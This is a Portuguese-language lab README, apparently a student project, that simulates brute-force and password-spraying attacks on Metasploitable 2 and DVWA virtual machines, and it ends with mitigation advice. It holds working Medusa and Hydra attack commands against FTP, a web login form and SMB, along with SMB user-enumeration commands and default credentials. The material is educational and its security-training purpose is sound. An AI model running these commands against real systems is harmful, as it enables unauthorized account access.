# Desafio Prático: Ataques de Força Bruta com Kali Linux e Medusa

Projeto de laboratório para simular ataques de força bruta e password spraying em um ambiente **isolado e controlado**, utilizando Kali Linux, a ferramenta Medusa e os ambientes intencionalmente vulneráveis Metasploitable 2 e DVWA. O objetivo é puramente educacional: entender como esses ataques funcionam na prática e discutir as respectivas medidas de mitigação.

> ⚠️ **Aviso:** todos os testes aqui descritos foram realizados em uma rede host-only, sem acesso à internet, contra máquinas virtuais criadas especificamente para fins de estudo (Metasploitable 2 e DVWA). Nenhum sistema de terceiros foi acessado. Não execute essas técnicas contra sistemas sem autorização explícita — isso é crime previsto na Lei 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da Internet.

---

## 📁 Estrutura do repositório

```
desafio-brute-force/
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
├── comandos/
│   ├── 01_ftp_bruteforce.sh
│   ├── 02_dvwa_bruteforce.sh
│   └── 03_smb_password_spraying.sh
├── evidencias/
│   └── (prints e outputs reais dos testes)
└── docs/
    └── (diagrama de rede, anotações extras)
```

---

## 🎯 Objetivo e escopo

- Configurar um laboratório local com duas VMs (Kali Linux e Metasploitable 2) em rede host-only.
- Executar três cenários de ataque:
  1. Força bruta em FTP
  2. Automação de tentativas em formulário web (DVWA)
  3. Password spraying em SMB com enumeração prévia de usuários
- Documentar comandos, resultados e recomendações de mitigação para cada cenário.

---

## 🖥️ Topologia do ambiente

| Máquina | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.101 |
| Metasploitable 2 | Alvo (FTP, DVWA, SMB) | 192.168.56.102 |

*(Adicionar aqui print do diagrama de rede / configuração do VirtualBox em `docs/`)*

### Como montar o ambiente

1. **Baixar as imagens**
   - Kali Linux (VM pronta): https://www.kali.org/get-kali/#kali-virtual-machines
   - Metasploitable 2: https://sourceforge.net/projects/metasploitable/

2. **Importar no VirtualBox**
   - Kali: `Arquivo > Importar Appliance` (.ova)
   - Metasploitable 2: criar VM tipo Linux/Ubuntu 64-bit, apontando o disco para o `.vmdk` extraído do zip

3. **Criar rede host-only**
   - `Arquivo > Ferramentas de Rede do Host > Criar` (gera ex: `vboxnet0`, `192.168.56.1/24`)
   - Em cada VM: `Configurações > Rede > Adaptador 1 > Adaptador Somente-Host`

4. **Subir as VMs**
   - Login padrão Metasploitable 2: `msfadmin` / `msfadmin`
   - Checar IP com `ifconfig` em ambas
   - Testar conectividade: `ping 192.168.56.102` a partir do Kali

5. **Acessar o DVWA**
   - Já vem instalado no Metasploitable 2, em `http://192.168.56.102/dvwa`
   - Login padrão: `admin` / `password`
   - Ajustar **DVWA Security Level** para `Low` (facilita os testes iniciais)

---

## 🛠️ Ferramentas utilizadas

| Ferramenta | Função |
|---|---|
| Medusa | Ataques de força bruta/paralelos em múltiplos serviços |
| Hydra *(alternativa citada)* | Brute force em formulários web com sessão dinâmica |
| enum4linux / smbclient / nmap | Enumeração de usuários e serviços SMB |
| VirtualBox | Virtualização e isolamento de rede |

---

## 📝 Wordlists

Wordlists simples, propositalmente baseadas em credenciais fracas/padrão comuns — ver `wordlists/usuarios.txt` e `wordlists/senhas.txt`.

---

## 💥 Cenário 1 — Força bruta em FTP

Script: [`comandos/01_ftp_bruteforce.sh`](comandos/01_ftp_bruteforce.sh)

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

**Resultado esperado:** o Metasploitable 2 possui a conta padrão `msfadmin:msfadmin` com acesso FTP, o que é rapidamente encontrado pela ferramenta.

**Validação de acesso:**
```bash
ftp 192.168.56.102
# login: msfadmin / senha: msfadmin
```

*(Inserir aqui print do output do Medusa e da validação manual em `evidencias/`)*

---

## 💥 Cenário 2 — Automação de tentativas no DVWA (formulário web)

Script: [`comandos/02_dvwa_bruteforce.sh`](comandos/02_dvwa_bruteforce.sh)

Pré-requisito: capturar o `PHPSESSID` da sessão (via Burp Suite ou DevTools do navegador) e o security level `low`.

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/senhas.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m COOKIE:"security=low; PHPSESSID=<sessao_capturada>"
```

**Alternativa testada (Hydra)** — lida melhor com cookies/sessão dinâmicos:
```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

**Observação importante:** em Security Level `Medium`/`High`, o DVWA adiciona token anti-CSRF ao formulário, o que quebra esse tipo de automação simples — essa é, inclusive, uma das mitigações discutidas abaixo.

*(Inserir aqui print do output e da tentativa de login validada em `evidencias/`)*

---

## 💥 Cenário 3 — Password spraying em SMB com enumeração de usuários

Script: [`comandos/03_smb_password_spraying.sh`](comandos/03_smb_password_spraying.sh)

**Etapa 1 — Enumeração de usuários:**
```bash
enum4linux -U 192.168.56.102
# ou
smbclient -L //192.168.56.102/ -N
nmap -p 445 --script smb-enum-users 192.168.56.102
```

**Etapa 2 — Password spraying** (senha fixa, vários usuários — reduz risco de lockout em comparação ao brute force clássico):
```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p "123456" -M smbnt
```

*(Inserir aqui print da enumeração e do spraying em `evidencias/`)*

---

## 🛡️ Recomendações de mitigação

| Serviço | Recomendações |
|---|---|
| **FTP** | Desabilitar contas padrão/fracas; preferir SFTP/FTPS; usar `fail2ban` ou rate limiting por IP; monitorar logs de autenticação |
| **Aplicações web (DVWA)** | Implementar CAPTCHA após N tentativas; usar tokens anti-CSRF; bloqueio/lockout temporário de conta; MFA; WAF |
| **SMB** | Políticas de senha forte e complexidade mínima; desabilitar SMBv1; lockout de conta após tentativas falhas; auditoria e alertas de logon; segmentação de rede |
| **Geral** | Monitoramento com SIEM, alertas de múltiplas tentativas falhas, princípio do menor privilégio, não reutilizar credenciais padrão em produção |

---

## 📚 Aprendizados

*(Espaço para reflexões pessoais sobre o que foi aprendido durante o desafio — diferenças entre brute force e password spraying, dificuldades encontradas, limitações das ferramentas, importância da defesa em profundidade, etc.)*

---

## ⚖️ Disclaimer

Este projeto foi desenvolvido exclusivamente para fins educacionais, em ambiente de laboratório isolado (rede host-only, sem acesso à internet), utilizando máquinas virtuais criadas propositalmente para prática de segurança ofensiva (Metasploitable 2, DVWA). Não deve ser replicado contra sistemas reais sem autorização expressa.
